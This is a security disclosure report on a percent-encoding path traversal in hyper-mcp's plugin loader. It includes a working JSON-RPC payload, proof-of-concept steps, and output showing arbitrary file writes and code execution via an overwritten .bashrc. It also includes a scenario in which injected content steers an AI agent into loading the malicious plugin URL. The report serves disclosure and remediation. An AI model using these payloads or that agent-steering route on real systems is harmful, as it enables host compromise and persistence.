# Path Traversal in HTTP/S3 Plugin Cache Path Construction allows Arbitrary File Write with Second-Stage Code Execution

## Report metadata

| Field | Value |
|---|---|
| Target | hyper-mcp (hyper-mcp-rs/hyper-mcp) |
| Version / commit | 0.8.3 (peeled commit `08353e866c53ff072af932bd977180596a3746f3`); runtime proof at `fb2b24fbbe662d0c01140987d1b6cb5aacf9bb62` |
| Engagement dir | $HOME/BugBounty/hyper-mcp/20261207/155119 |
| Generated (UTC) | 2026-12-07T15:55:32Z |
| Scope | Local build of upstream repository at HEAD; loopback test server; sandbox HOME under /tmp |
| Status | FINAL — v2.7 |
| Revision | v2.7 (2026-12-07T18:06:23Z): added a README contents index and inline timeline table; technical content unchanged. Prior: v2.6 (2026-12-07T18:04:26Z): added `INDEX.md`, a package-level file index with reading order; the VulnCheck submission snapshot remains tag `v2.5`; technical content unchanged. Prior: v2.5 (2026-12-07T18:00:02Z) submitted to VulnCheck, case `38ff3169-f8b8-4c4d-b252-26c41f70352b`; timeline restructured with a numbered index; submission tagged `v2.5`; technical content unchanged. Prior: v2.4 (2026-12-07T17:49:42Z) package published at https://github.com/Teycir/hyper-mcp-path-traversal-cve (tag `v2.4`) as the public reproduction package; v2.3 (2026-12-07T17:45:33Z) added the VulnCheck submission bundle (paste-ready details, VulnCheck timeline, plain-language attack path, attacker-cost analysis, range verification, manifest, priority record); no technical claims changed. Prior: v2.2 (2026-12-07T17:44:00Z) HTTP PoC verifies the `.meta` sidecar, evidence 01 regenerated, `SECURITY.md` no longer implies a private reporting channel exists; v2.1 (2026-12-07T17:31:00Z) isolated `HOME`/`XDG_CACHE_HOME`, CVSS attack vector deferred to CNA, S3 prerequisite stated; v2 (2026-12-07T17:22:31Z) provisional CVSS, version matrix, reproducible PoC paths, S3 evidence, GHSA novelty note. |
| Publication copy | Evidence 01/02/07 were regenerated with an isolated `HOME`/`XDG_CACHE_HOME`; no real-home paths appear in the evidence or in this report. |

## 1. Executive Summary

### 1.1 Background
Audit of `hyper-mcp` at upstream HEAD `fb2b24f` (release 0.8.3) to identify a vulnerability not already covered by public CVEs. The plugin loader was reviewed because WebAssembly plugins are explicitly the untrusted-content boundary. Existing CVEs for this product (CVE-2026-108698, CVE-2026-108699) cover OCI/Cosign signature verification in `src/wasm/oci.rs`; neither covers cache path construction.

### 1.2 Overall Posture
One High-severity arbitrary-file-write vulnerability: the HTTP and S3 plugin loaders validate URL path segments for `.`/`..` **before** percent-decoding them, then pass the decoded string to `PathBuf::push`. A `%2F`-prefixed segment decodes to an absolute path, which replaces the cache directory entirely. An attacker who can supply a plugin URL can therefore write attacker-controlled response bytes to any path writable by the hyper-mcp process, outside the WASM sandbox and outside any configured filesystem allowlist. The loader also appends `.meta` to that path and writes a JSON metadata file, so one request writes two attacker-selected files. A second-stage code-execution primitive was demonstrated by overwriting a sandboxed `~/.bashrc` and invoking an interactive shell: the planted command executed. This is not an immediate in-process RCE; it requires a later consumer of the written file.

The bug is reachable only when `dynamic_loading` is enabled and the client can invoke `hyper_mcp-load_plugin`; the default configuration leaves `dynamic_loading` false. The HTTP path was runtime-proven. The same defect exists in the S3 loader and is source-confirmed through the write calls, but was not runtime-proven because it requires AWS credentials.

### 1.3 Risk Profile

| Severity | Count | Finding IDs |
|---|---|---|
| Critical | 0 | — |
| High | 1 | RT-01 |
| Medium | 0 | — |
| Low | 0 | — |
| Informational | 0 | — |

Overall risk: **High (CVSS 8.8 provisional)**. The arbitrary write is deterministic and requires no race; code execution requires one additional local shell invocation, a common developer/agent workflow. The 8.8 score is **not established**: `AV:N` is unproven because the demonstration used MCP stdio with a loopback HTTP origin, so attack vector and final severity must be assessed by the CNA. The vector assumes a network-reachable MCP endpoint, the ability to invoke the load tool (`PR:L`), and `dynamic_loading=true`. A local stdio-only deployment with default settings is a lower-severity case, and no unauthenticated remote primitive was established.

### 1.4 Recommendation Summary

| Priority | Action | Finding |
|---|---|---|
| P1 | Reject decoded segments containing `/`, `\`, or equal to `.`/`..`; better, hash the full URL to a single cache filename and never map URL paths to filesystem paths | RT-01 |
| P1 | Apply the identical fix to `src/wasm/s3.rs` | RT-01 |
| P2 | Assert the final resolved path is under `cache_dir()` after canonicalization | RT-01 |
| P2 | Keep `dynamic_loading` false by default; restrict plugin hosts and run with minimal filesystem privileges | RT-01 |

## 2. Scope & Methodology

- **In-scope assets:** `https://github.com/hyper-mcp-rs/hyper-mcp`, local build at commit `fb2b24f`; loopback HTTP server used as a controlled plugin origin; sandboxed `HOME=/tmp/opencode/hmcp-poc/home`.
- **Constraints:** no writes to real user files; all three PoCs set `HOME` and `XDG_CACHE_HOME` to `/tmp/opencode/hmcp-poc/home`, so plugin caches and planted files stay under `/tmp/opencode/hmcp-poc`; loopback-only network; no cloud credentials used.
- **Methodology (PTES):** source review of `src/wasm/http.rs`, `src/wasm/s3.rs`, `src/wasm/cache.rs`, `src/service.rs`, `src/config.rs` → build → controlled exploitation → post-exploitation (`.bashrc` execution) → duplicate/novelty check → reporting.
- **Negative control:** a URL containing literal `../` segments was sent through the same path. The URL parser normalizes `..` before the loader sees it, and the resulting file was written **inside** the isolated cache directory (`/tmp/opencode/hmcp-poc/home/.cache/hyper-mcp/...`), not at the attempted `/tmp` target. This isolates percent-decoding as the root cause.

## 3. Findings Summary

| ID | Severity | CVSS 3.1 | CWE | Title | Status |
|----|----------|----------|-----|-------|--------|
| RT-01 | High | 8.8 (provisional; AV unconfirmed) | CWE-22 | Path traversal in HTTP/S3 plugin cache path construction allows arbitrary file write with second-stage code execution | Verified; CVSS provisional |

## 4. Findings Detail

### RT-01 — Path traversal in HTTP/S3 plugin cache path construction allows arbitrary file write with second-stage code execution

- **Severity:** High
- **CVSS 3.1:** 8.8 (provisional; attack vector not established) — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` — https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H
- **CVSS justification:** Provisional, not an established score. `AV:N` is not demonstrated: the PoC drives hyper-mcp over MCP stdio with a loopback HTTP origin, and no network-reachable MCP deployment was tested. Two distinct scenarios exist: (a) an actor able to invoke the tool directly and (b) an attacker supplying content that induces an agent to invoke it; their privilege assumptions differ. The CNA is asked to determine attack vector and final score. The shown vector further assumes `dynamic_loading=true` and ability to invoke `hyper_mcp-load_plugin` (`PR:L`); local stdio-only and default-`dynamic_loading=false` deployments score lower. The finding does not depend on any particular CVSS value.
- **CWE:** CWE-22 (Improper Limitation of a Pathname to a Restricted Directory / Path Traversal)
- **Affected URL/Area:** `src/wasm/http.rs:70-76` (`load_wasm`), `src/wasm/s3.rs:39-45` (`load_wasm_from_s3_or_cache`)
- **Affected versions:** `v0.7.4`, `v0.8.0`, `v0.8.1`, `v0.8.2`, `v0.8.3` (source matrix verified in `evidence/10-version-matrix.txt`); runtime proof at upstream `main` `fb2b24f` (loader source identical to `v0.8.3`); pre-`v0.7.4` not assessed
- **Difficulty to exploit:** Low
- **Authentication required:** No at the loader; caller must be able to invoke `hyper_mcp-load_plugin` (CVSS `PR:L`). Transport may be local stdio or an exposed MCP endpoint.
- **User interaction required:** No (agent/client must issue the tool call; no victim UI action)
- **Verified at (UTC):** 2026-12-07T15:51:20Z (arbitrary write and `.bashrc` second-stage execution); 2026-12-07T15:53:04Z (negative control); version matrix re-verified 2026-12-07T17:11:16Z

#### Issue Description

`load_wasm` builds a cache path from the plugin URL:

```rust
let mut wasm_path = cache_dir();
wasm_path.push(url.scheme());
wasm_path.push(url.host_str()...);
wasm_path.push(url.port_or_known_default()...);
for path_segment in url.path_segments()... {
    if !(path_segment.is_empty() || path_segment == "." || path_segment == "..") {
        wasm_path.push(percent_decode_str(path_segment).decode_utf8()?.as_ref() as &str);
    }
}
```

The check inspects the **raw** segment, but the value pushed is the **decoded** segment. `%2F` decodes to `/`; a decoded value beginning with `/` is absolute, and `PathBuf::push` replaces the accumulated path instead of appending. `%2e%2e` similarly becomes `..` after the check. The file is written from the HTTP response before WASM validation runs, so the tool returns a compile error while the file remains on disk. The loader also derives `meta_path` by appending `.meta` to the same attacker-controlled path and writes JSON metadata there, so one request writes two attacker-selected files.

The same construction and write pattern exists in the S3 loader (`src/wasm/s3.rs`). OCI loading is not affected by this specific pattern. S3 exploitation additionally requires the attacker to control or predict an existing object whose key matches the URL path, because the loader uses that path as the S3 object key to fetch the body; the destination-path defect is present but this full S3 chain was not independently demonstrated.

#### Attack Scenario

An operator enables `dynamic_loading` so an agent can install plugins at runtime. The agent processes attacker-influenced content (a tool result, web page, or repository file) that instructs it to load a plugin from a URL the attacker controls. The URL carries `%2F`-encoded segments pointing at `~/.bashrc`, an SSH `authorized_keys`, a shell profile, a service unit, or any file the hyper-mcp user can write. The attacker's server returns the payload as the response body. hyper-mcp writes the body to the attacker-chosen path and writes JSON metadata to the same path plus `.meta`. On the next interactive shell, the planted command runs outside the WASM sandbox with the user's privileges.

#### Steps to Reproduce / PoC

Prerequisites: Linux x86_64, Rust 1.96.1, Python 3.12, `git`, and a build of the target commit. PoC scripts are in `poc/`; they create `/tmp/opencode/hmcp-poc` and its `config.json` automatically, default to `~/Repos/hyper-mcp/target/release/hyper-mcp` (override with `HMCP_BIN`), and run hyper-mcp with `HOME`/`XDG_CACHE_HOME` set under `/tmp/opencode/hmcp-poc/home`.

1. Clone and build the vulnerable commit:
   ```bash
   git clone https://github.com/hyper-mcp-rs/hyper-mcp.git
   cd hyper-mcp
   git checkout fb2b24fbbe662d0c01140987d1b6cb5aacf9bb62
   cargo build --release
   ```
2. Optional manual config: `mkdir -p /tmp/opencode/hmcp-poc && cp poc/config.json /tmp/opencode/hmcp-poc/config.json`. The scripts do this automatically when the file is absent.
3. Run the HTTP write PoC from this repository:
   ```bash
   python3 poc/poc_path_traversal.py
   ```
4. Observe `FILE_EXISTS: True` with the server body even though the tool reports `isError: true`, and `META_EXISTS: True` with `META_CONTENT` showing the companion `OWNED.txt.meta` written to the same attacker-chosen path.
5. Run the second-stage execution PoC:
   ```bash
   python3 poc/poc_rce_via_bashrc.py
   ```
6. Observe `BASHRC_WRITTEN: True` and then `MARKER: RCE_OK`; the script writes `.bashrc` through the traversal and runs `bash -i -c true` with a sandboxed `HOME`.
7. Run the negative control:
   ```bash
   python3 poc/negative_control_literal_dotdot.py
   ```
8. Observe `ESCAPED_TARGET_EXISTS: False` and the cache path under `/tmp/opencode/hmcp-poc/home/.cache/hyper-mcp/...`, proving literal `../` is not the primitive.

#### Request

```json
{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"hyper_mcp-load_plugin","arguments":{"name":"evil","config":{"url":"http://127.0.0.1:55343/%2Ftmp%2Fopencode%2Fhmcp-poc%2FOWNED.txt"}}}}
```

#### Response

```json
{"jsonrpc": "2.0", "id": 2, "result": {"content": [{"type": "text", "text": "Error loading plugin evil: expected `(`\n     --> <anon>:1:1\n      |\n    1 | PWNED_BY_HYPERMCP_TRAVERSAL_14193efe8ae9e77bf678470f392fc036f24a621a9f8087a345e3590db30cf7fb\n      | ^"}], "isError": true}}
```

Both files are nevertheless present:

```
FILE_EXISTS: True
FILE_BYTES: b'PWNED_BY_HYPERMCP_TRAVERSAL_14193efe8ae9e77bf678470f392fc036f24a621a9f8087a345e3590db30cf7fb'
FILE_SHA256: 45c11c7a3050e18d491ad75131e26dd89875065a8743bbf5355e29f61a882657
META_EXISTS: True
META_CONTENT: {"etag":null,"last_modified":null,"url":"http://127.0.0.1:55343/%2Ftmp%2Fopencode%2Fhmcp-poc%2FOWNED.txt"}
META_SHA256: c40fcc432526288aabacae54642f12f2b4854cc8d7776e3db7406e815d796d33
```

RCE chain:

```
URL: http://127.0.0.1:40143/%2Ftmp%2Fopencode%2Fhmcp-poc%2Fhome%2F.bashrc
BASHRC_WRITTEN: True
BASHRC_SHA: 16b6d67786f6a2fad45f19941184dde3c589cbfef5fd82a3cf75170428c401bf
BASH_RC: 0
MARKER: RCE_OK
MARKER_SHA: 704984d94917e9108dd47ee93714cad1b150078dfd36e828182fe0d82eed07d4
```

#### Evidence artifacts

- `evidence/01-path-traversal-http.txt` — SHA256 `5043f1959232caa6a4cec76dc6b9c165c65f1fac7f9f9e76efe5c76b19645bc4`
- `evidence/02-rce-bashrc.txt` — SHA256 `f4c136b1648805960fa1ee7b73aae2c4700f9b0a0becee0fe57a649f4fe81956`
- `evidence/04-http-vuln-source.txt` — SHA256 `b4c3b9a0b6f68b24abd627f6794cb7f9741f7d400e1edfdb2e802f1220b9abd0`
- `evidence/05-s3-vuln-source.txt` — SHA256 `513b3e54fe94a059dc43541a324e13745942c2d16866f82634ebf5d75e534d61`
- `evidence/07-negative-control-literal-dotdot.txt` — SHA256 `ba73e5f2c4ec10bdfc447f177199b321dc733f0de5686df17eb938159392456d`
- `evidence/09-cve-novelty-20261207.txt` — SHA256 `f8397825708972bb7b62bf9b014d1221796bb01c210da30b3809913318de38d5`
- `evidence/10-version-matrix.txt` — SHA256 `93b35977c80fee03c588ecfe0fdf22ec7d3416daecfc73134b07dbe2870daf2f`
- `poc/config.json` — SHA256 `a583829e4ce303ddd9150b136f050193362f28053f55927445b5c19be2ad63ac`
- `poc/poc_path_traversal.py` — SHA256 `1a02d03a7659ff513655e674949e13f01ebdbf5f1db707b7dec2af52ee52c731`
- `poc/poc_rce_via_bashrc.py` — SHA256 `63d9354beb793508c36259adc7d1300f9991fb360f0fcfd3bec78387ac7de4f6`
- `poc/negative_control_literal_dotdot.py` — SHA256 `9c7014c986e006ae3bd608ab3ecada4f926b00af399618942124cae993a08e3e`

Verbatim PoC output:
```
URL: http://127.0.0.1:55343/%2Ftmp%2Fopencode%2Fhmcp-poc%2FOWNED.txt
POC_HOME: /tmp/opencode/hmcp-poc/home
XDG_CACHE_HOME: /tmp/opencode/hmcp-poc/home/.cache
SERVER_HITS: ['/%2Ftmp%2Fopencode%2Fhmcp-poc%2FOWNED.txt']
TOOL_RESULT: {"jsonrpc": "2.0", "id": 2, "result": {"content": [{"type": "text", "text": "Error loading plugin evil: expected `(`\n     --> <anon>:1:1\n      |\n    1 | PWNED_BY_HYPERMCP_TRAVERSAL_14193efe8ae9e77bf678470f392fc036f24a621a9f8087a345e3590db30cf7fb\n      | ^"}], "isError": true}}
FILE_EXISTS: True
FILE_BYTES: b'PWNED_BY_HYPERMCP_TRAVERSAL_14193efe8ae9e77bf678470f392fc036f24a621a9f8087a345e3590db30cf7fb'
FILE_SHA256: 45c11c7a3050e18d491ad75131e26dd89875065a8743bbf5355e29f61a882657
META_EXISTS: True
META_CONTENT: {"etag":null,"last_modified":null,"url":"http://127.0.0.1:55343/%2Ftmp%2Fopencode%2Fhmcp-poc%2FOWNED.txt"}
META_SHA256: c40fcc432526288aabacae54642f12f2b4854cc8d7776e3db7406e815d796d33
STDERR_TAIL: 
```

Verbatim RCE output:
```
URL: http://127.0.0.1:40143/%2Ftmp%2Fopencode%2Fhmcp-poc%2Fhome%2F.bashrc
POC_HOME: /tmp/opencode/hmcp-poc/home
XDG_CACHE_HOME: /tmp/opencode/hmcp-poc/home/.cache
HITS: ['/%2Ftmp%2Fopencode%2Fhmcp-poc%2Fhome%2F.bashrc']
RESULT: {"jsonrpc": "2.0", "id": 2, "result": {"content": [{"type": "text", "text": "Error loading plugin evil: expected `(`\n     --> <anon>:1:1\n      |\n    1 | echo RCE_OK > /tmp/opencode/hmcp-poc/RCE_MARKER\n      | ^"}], "isError": true}}
BASHRC_WRITTEN: True
BASHRC_SHA: 16b6d67786f6a2fad45f19941184dde3c589cbfef5fd82a3cf75170428c401bf
BASH_RC: 0
MARKER: RCE_OK
MARKER_SHA: 704984d94917e9108dd47ee93714cad1b150078dfd36e828182fe0d82eed07d4
```

Verbatim negative control:
```
URL: http://127.0.0.1:51467/../../../../tmp/opencode/hmcp-poc/NEG.txt
POC_HOME: /tmp/opencode/hmcp-poc/home
XDG_CACHE_HOME: /tmp/opencode/hmcp-poc/home/.cache
CACHE_ROOT: /tmp/opencode/hmcp-poc/home/.cache/hyper-mcp
SERVER_HITS: ['/tmp/opencode/hmcp-poc/NEG.txt']
TOOL_IS_ERROR: True
ESCAPED_TARGET_EXISTS: False
CACHE_PATH_FOUND: ['/tmp/opencode/hmcp-poc/home/.cache/hyper-mcp/http/127.0.0.1/51467/tmp/opencode/hmcp-poc/NEG.txt']
CACHE_SHA256: 64bec3818fa1310fb0205b7096518d3878267c43f66662e6e3f4a26b69c92da4
```

#### Impact

Any party able to cause the MCP client/agent to call `hyper_mcp-load_plugin` with an attacker-chosen URL can write arbitrary bytes to any file writable by the hyper-mcp process. This bypasses the WASM sandbox, `allowed_paths`, and host-function restrictions because the write happens in the host loader before the plugin is instantiated. The loader writes both the chosen file and a `.meta` companion. Realistic consequences: overwrite shell startup files, SSH `authorized_keys`, `git` hooks, service units, or application configs to obtain code execution or persistence; corrupt or replace files to cause denial of service. The demonstrated `.bashrc` chain yields second-stage code execution with the hyper-mcp user's privileges after a later shell invocation; this is not immediate in-process RCE. Because the write is deterministic and requires no race, the write primitive is reliable.

Who can exploit: a remote attacker who controls a plugin URL consumed by an agent, or a local user who can direct the agent. Access needed: the ability to invoke the MCP tool, plus `dynamic_loading` enabled. Scale: deployments that enable runtime plugin loading, especially agent frameworks that ingest untrusted text. Business impact: host compromise, credential theft, persistence, and supply-chain-style abuse of the MCP host.

#### Affected Demographic

Hyper-mcp users who enable `dynamic_loading` (documented feature for runtime plugin install/uninstall) and expose the load tool to an agent or remote MCP client. Default installations with `dynamic_loading: false` are not reachable through this tool, though the defect remains latent in the code.

#### Novelty / duplicate status

Checked 2026-12-07T16:33:08Z and updated 2026-12-07T17:04:26Z. No matching public advisory was identified for this cache path construction. The two existing `hyper-mcp` CVEs are unrelated OCI/Cosign issues: `CVE-2026-108698` (CWE-367) and `CVE-2026-108699` (CWE-347). `GHSA-PHV4-C98F-77H3` is associated with `CVE-2026-108698`, not this HTTP/S3 cache path traversal. NVD, OSV, GitHub security advisories, GitHub issues/PRs, Snyk, and global code search were checked; absence of a public match is not proof that no private report exists.

#### Recommended Fix

Primary fix: do not derive filesystem paths from URL paths. Hash the normalized URL (as the code already does for query strings) and use the digest as the cache filename, storing URL metadata separately. If the directory layout must be retained, decode each segment first and reject any decoded segment that is `.`, `..`, empty, contains `/` or `\`, or is absolute; then verify `wasm_path.starts_with(cache_dir())` after canonicalization. Apply the same change to `src/wasm/s3.rs`.

Quick mitigation: keep `dynamic_loading` false; restrict plugin URLs to trusted hosts; run hyper-mcp as an unprivileged account with a read-only home and no access to sensitive config paths.

Defense in depth: enforce a filesystem sandbox for the host process, disallow writes outside an explicit plugin cache, and add a regression test with `%2F`, `%2e%2e`, double-encoded, and mixed-case percent encodings.

#### References

- CWE-22: https://cwe.mitre.org/data/definitions/22.html
- OWASP Path Traversal: https://owasp.org/www-community/attacks/Path_Traversal
- Vulnerable code: https://github.com/hyper-mcp-rs/hyper-mcp/blob/v0.8.3/src/wasm/http.rs#L70-L76
- Same pattern, S3: https://github.com/hyper-mcp-rs/hyper-mcp/blob/v0.8.3/src/wasm/s3.rs#L39-L45
- Unrelated existing CVEs: CVE-2026-108698 (CWE-367), CVE-2026-108699 (CWE-347), both OCI/Cosign in `src/wasm/oci.rs`

## 5. Appendix

### 5.1 Evidence inventory

```
5043f1959232caa6a4cec76dc6b9c165c65f1fac7f9f9e76efe5c76b19645bc4  evidence/01-path-traversal-http.txt
f4c136b1648805960fa1ee7b73aae2c4700f9b0a0becee0fe57a649f4fe81956  evidence/02-rce-bashrc.txt
9dc6f40823c6c10d4457f551f6c210b72554cebe12634fcc356ff99b72f3c50b  evidence/03-build-metadata.txt
b4c3b9a0b6f68b24abd627f6794cb7f9741f7d400e1edfdb2e802f1220b9abd0  evidence/04-http-vuln-source.txt
513b3e54fe94a059dc43541a324e13745942c2d16866f82634ebf5d75e534d61  evidence/05-s3-vuln-source.txt
4094f9cc0d49295d485d9b676ba9b23975119d91f45c9dc3cc6a20a4d6c696dd  evidence/06-duplicate-check.txt
ba73e5f2c4ec10bdfc447f177199b321dc733f0de5686df17eb938159392456d  evidence/07-negative-control-literal-dotdot.txt
8d4a1e7d64702aa43fb4584e899fcd1b0828ddc6079612332b2a4afb2eb04023  evidence/08-duplicate-clarification.txt
f8397825708972bb7b62bf9b014d1221796bb01c210da30b3809913318de38d5  evidence/09-cve-novelty-20261207.txt
93b35977c80fee03c588ecfe0fdf22ec7d3416daecfc73134b07dbe2870daf2f  evidence/10-version-matrix.txt
a583829e4ce303ddd9150b136f050193362f28053f55927445b5c19be2ad63ac  poc/config.json
9c7014c986e006ae3bd608ab3ecada4f926b00af399618942124cae993a08e3e  poc/negative_control_literal_dotdot.py
1a02d03a7659ff513655e674949e13f01ebdbf5f1db707b7dec2af52ee52c731  poc/poc_path_traversal.py
63d9354beb793508c36259adc7d1300f9991fb360f0fcfd3bec78387ac7de4f6  poc/poc_rce_via_bashrc.py
```

### 5.2 Tools used

- rustc 1.96.1 (31fca3adb 2026-06-26), cargo 1.96.1
- Python 3.12.3
- hyper-mcp source `v0.8.3` (tag object `b1285f0...`, commit `08353e8...`); runtime test at upstream `main` `fb2b24f` (loader source identical to `v0.8.3`)
- curl 8.x, jq, git

### 5.3 Falsified / refuted items

- **Literal `../` traversal:** refuted as an escape primitive. `url::Url` normalizes literal dot segments before `path_segments()`; the file landed at the isolated cache path `/tmp/opencode/hmcp-poc/home/.cache/hyper-mcp/http/127.0.0.1/51467/tmp/opencode/hmcp-poc/NEG.txt`, not at `/tmp/opencode/hmcp-poc/NEG.txt`. The vulnerability depends on percent-encoded separators/dots, not literal ones.
- **OCI loader:** not affected by this path-construction pattern; existing CVE-2026-108698/108699 are separate signature-verification issues.
- **S3 loader:** same vulnerable construction confirmed by source review, but not runtime-proven because a live S3 bucket and credentials were out of scope.
- **Auth prefix matching:** `add_auth` uses `url.to_string().starts_with(prefix)`, which allows `https://api.example.com@evil/` to match a configured `https://api.example.com` prefix. `RUNTIME_CONFIG.md` documents prefix matching as intended behavior; not claimed as a finding here and not runtime-proven.
